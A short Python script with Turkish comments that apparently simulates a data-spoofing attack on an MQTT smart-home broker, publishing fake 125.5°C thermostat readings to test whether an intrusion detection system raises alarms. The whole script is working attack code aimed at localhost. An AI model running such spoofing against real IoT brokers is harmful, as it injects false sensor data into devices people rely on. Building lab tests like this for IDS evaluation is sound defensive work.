import json
import time
import sys
import paho.mqtt.client as mqtt

# Mosquitto Broker parametreleri
BROKER_HOST = "127.0.0.1"
BROKER_PORT = 1883
CLIENT_ID = "Attacker_Data_Spoofer"

def run_spoofing_attack():
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=CLIENT_ID)
    
    try:
        print("[*] Hedef broker'a bağlanılıyor...")
        client.connect(BROKER_HOST, BROKER_PORT, keepalive=60)
    except Exception as e:
        print(f"[!] Bağlantı başarısız. Mosquitto broker açık mı? Hata: {e}")
        sys.exit(1)

    # Hedef topic: Termostat sıcaklık yayını
    topic = "smart_home/living_room/thermostat"

    # Saldırı Yükü: Fiziksel sınır dışı (125.5°C) sahte veri enjeksiyonu
    spoofed_payload = {
        "device_id": "thermostat_living_room",
        "temperature": 125.5,
        "humidity": 10.0,
        "status": "tampered",
        "timestamp": time.time()
    }

    print(f"[*] Saldırı başlatılıyor -> Hedef Topic: {topic}")
    print(f"[*] Gönderilen Sahte Veri: {spoofed_payload}")

    try:
        # Broker'a kural ihlali yapan sahte telemetri paketleri basar
        for i in range(1, 4):
            client.publish(topic, json.dumps(spoofed_payload), qos=1)
            print(f"[+] Sahte paket {i}/3 iletildi.")
            time.sleep(2)
        print("\n[V] Saldırı simülasyonu başarıyla tamamlandı. IDS alarmlarını kontrol edin.")
    except KeyboardInterrupt:
        print("\n[!] İşlem kullanıcı tarafından durduruldu.")
    finally:
        client.disconnect()

if __name__ == "__main__":
    run_spoofing_attack()